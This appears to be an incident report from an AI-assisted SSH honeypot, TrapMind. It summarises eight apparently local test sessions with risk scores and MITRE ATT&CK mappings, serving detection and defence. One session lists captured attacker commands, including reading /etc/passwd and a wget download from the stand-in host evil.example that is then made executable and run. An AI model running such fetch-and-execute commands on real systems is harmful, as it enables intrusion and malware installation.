# TrapMind AI Honeypot - Incident Report

Sessions captured: 8
Total events: 32

## Session 4b661adf

- Attacker IP: 127.0.0.1
- Username tried: -
- Login attempts: 0 ()
- Commands captured: 0
- Main intent: none
- Risk score: **0/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session ca37dd04

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 2 (password, letmein)
- Commands captured: 0
- Main intent: none
- Risk score: **16/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session 39bbf57b

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 2 (letmein, letmein)
- Commands captured: 0
- Main intent: none
- Risk score: **16/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session 64b2cd1b

- Attacker IP: 127.0.0.1
- Username tried: -
- Login attempts: 0 ()
- Commands captured: 0
- Main intent: none
- Risk score: **0/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session a7c42e9e

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 1 (admin123)
- Commands captured: 0
- Main intent: none
- Risk score: **8/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session 7278b4c3

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 2 (letmein, letmein)
- Commands captured: 0
- Main intent: none
- Risk score: **16/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session 62b7b215

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 3 (admin123, password, letmein)
- Commands captured: 0
- Main intent: none
- Risk score: **24/100**
- Verdict: **LOW - scan or weak attempt**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|

## Session aae87eac

- Attacker IP: 127.0.0.1
- Username tried: root
- Login attempts: 3 (admin123, password, letmein)
- Commands captured: 8
- Main intent: recon
- Risk score: **100/100**
- Verdict: **CRITICAL - attacker tried to install/run malware**

| Command | AI intent | Confidence | MITRE ATT&CK |
|---|---|---|---|
| `whoami` | recon | 70% | T1083 File and Directory Discovery / T1033 System Owner Discovery |
| `ls -la` | recon | 78% | T1083 File and Directory Discovery / T1033 System Owner Discovery |
| `cat /etc/password` | recon | 58% | T1083 File and Directory Discovery / T1033 System Owner Discovery |
| `cat /etc/passwd` | recon | 67% | T1083 File and Directory Discovery / T1033 System Owner Discovery |
| `wget http://evil.example/payload` | malware_download | 84% | T1105 Ingress Tool Transfer |
| `chmod +x payload` | execution | 66% | T1059 Command and Scripting Interpreter |
| `./payload` | execution | 55% | T1059 Command and Scripting Interpreter |
| `exit` | benign | 90% | No technique |
